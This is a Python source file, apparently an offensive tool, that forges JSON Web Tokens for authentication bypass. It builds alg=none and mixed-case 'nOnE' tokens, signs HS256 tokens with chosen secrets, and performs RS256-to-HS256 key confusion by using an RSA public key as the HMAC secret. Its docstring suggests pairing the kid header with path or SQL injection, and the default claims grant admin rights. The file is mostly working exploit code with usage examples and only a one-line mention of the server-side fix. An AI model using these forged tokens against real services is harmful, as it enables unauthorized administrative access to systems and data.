"""jwt_forge.py - forge/verify JWTs for the three classic auth bypasses.

Modes
-----
  --none                       header alg=none, empty signature
  --none --variant mixed       alg=None / alg=nOnE case games (parser-dependent)
  --hs256 --secret KEY         symmetric token you control
  --confuse --pubkey pub.pem   RS256 -> HS256 key confusion: sign HS256 using
                               the RSA *public* key bytes as the HMAC secret
  --decode TOKEN               show header/payload
  --verify --secret KEY --token T   local HS256 check (no deps)

Examples
--------
  python jwt_forge.py --none --claims '{"sub":"admin","role":"admin"}'
  python jwt_forge.py --hs256 --secret s3cr3t --claims '{"sub":"admin"}'
  python jwt_forge.py --confuse --pubkey pub.pem --claims '{"sub":"admin"}'
  python jwt_forge.py --genkey pub.pem priv.pem     # make an RSA pair to test with

Why each works
--------------
alg=none      : the verifier reads `alg` from the attacker-supplied header and
                has a `none` branch (or a `switch` fallthrough) -> no signature
                check at all.
key confusion : verifier expects RS256 (asymmetric) but trusts the header. If
                the library dispatches on `alg` and uses `secret_or_key` as the
                HMAC key, feeding the public key (which the attacker has) makes
                HS256 verify. Fix on the server side is to pin the algorithm.
kid injection : --kid sets the header kid; combine with a path/SQLi payload when
                the server resolves keys by that field.
"""
import base64
import hashlib
import hmac
import json
import sys


def b64u(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64u_dec(s: str) -> bytes:
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def seg(obj) -> str:
    return b64u(json.dumps(obj, separators=(",", ":")).encode())


def sign_hs256(header: dict, payload: dict, key: bytes) -> str:
    h = seg(header)
    p = seg(payload)
    msg = (h + "." + p).encode()
    sig = hmac.new(key, msg, hashlib.sha256).digest()
    return h + "." + p + "." + b64u(sig)


def verify_hs256(token: str, key: bytes) -> bool:
    try:
        h, p, s = token.split(".")
    except ValueError:
        return False
    msg = (h + "." + p).encode()
    want = hmac.new(key, msg, hashlib.sha256).digest()
    try:
        got = b64u_dec(s)
    except Exception:
        return False
    return hmac.compare_digest(want, got)


def opt(argv, name, default=None):
    return argv[argv.index(name) + 1] if name in argv else default


def main(argv):
    if len(argv) < 2:
        print(__doc__)
        return 2

    if "--genkey" in argv:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import rsa
        pub_path = opt(argv, "--genkey")
        priv_path = argv[argv.index("--genkey") + 2] if len(argv) > argv.index("--genkey") + 2 else None
        key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        priv = key.private_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PrivateFormat.PKCS8,
            encryption_algorithm=serialization.NoEncryption())
        pub = key.public_key().public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo)
        open(pub_path, "wb").write(pub)
        print("pub  ->", pub_path)
        if priv_path:
            open(priv_path, "wb").write(priv)
            print("priv ->", priv_path)
        return 0

    claims = json.loads(opt(argv, "--claims", '{"sub":"admin","role":"admin"}'))

    if "--decode" in argv:
        tok = opt(argv, "--decode")
        parts = tok.split(".")
        print("header :", json.loads(b64u_dec(parts[0])))
        print("payload:", json.loads(b64u_dec(parts[1])))
        print("sig    :", parts[2] if len(parts) > 2 else "<none>")
        return 0

    if "--none" in argv:
        alg = "none"
        if opt(argv, "--variant") == "mixed":
            alg = "nOnE"
        header = {"alg": alg, "typ": "JWT"}
        if "--kid" in argv:
            header["kid"] = opt(argv, "--kid")
        tok = seg(header) + "." + seg(claims) + "."
        print(tok)
        print("\n# no signature segment content; some parsers also accept the")
        print("# token without the trailing dot: " + seg(header) + "." + seg(claims))
        return 0

    if "--hs256" in argv:
        secret = opt(argv, "--secret", "secret").encode()
        header = {"alg": "HS256", "typ": "JWT"}
        if "--kid" in argv:
            header["kid"] = opt(argv, "--kid")
        tok = sign_hs256(header, claims, secret)
        print(tok)
        if "--verify" in argv:
            print("\nverify:", verify_hs256(tok, secret))
        return 0

    if "--confuse" in argv:
        pub_path = opt(argv, "--pubkey")
        if not pub_path:
            print("--confuse needs --pubkey <public.pem>")
            return 2
        key = open(pub_path, "rb").read()
        header = {"alg": "HS256", "typ": "JWT"}
        if "--kid" in argv:
            header["kid"] = opt(argv, "--kid")
        tok = sign_hs256(header, claims, key)
        print(tok)
        print("\n# HS256 HMAC key = raw bytes of the public key file (%d bytes)" % len(key))
        print("# send with Authorization: Bearer <token>; server that dispatches")
        print("# on header.alg will verify with the same public key material.")
        return 0

    print(__doc__)
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv))
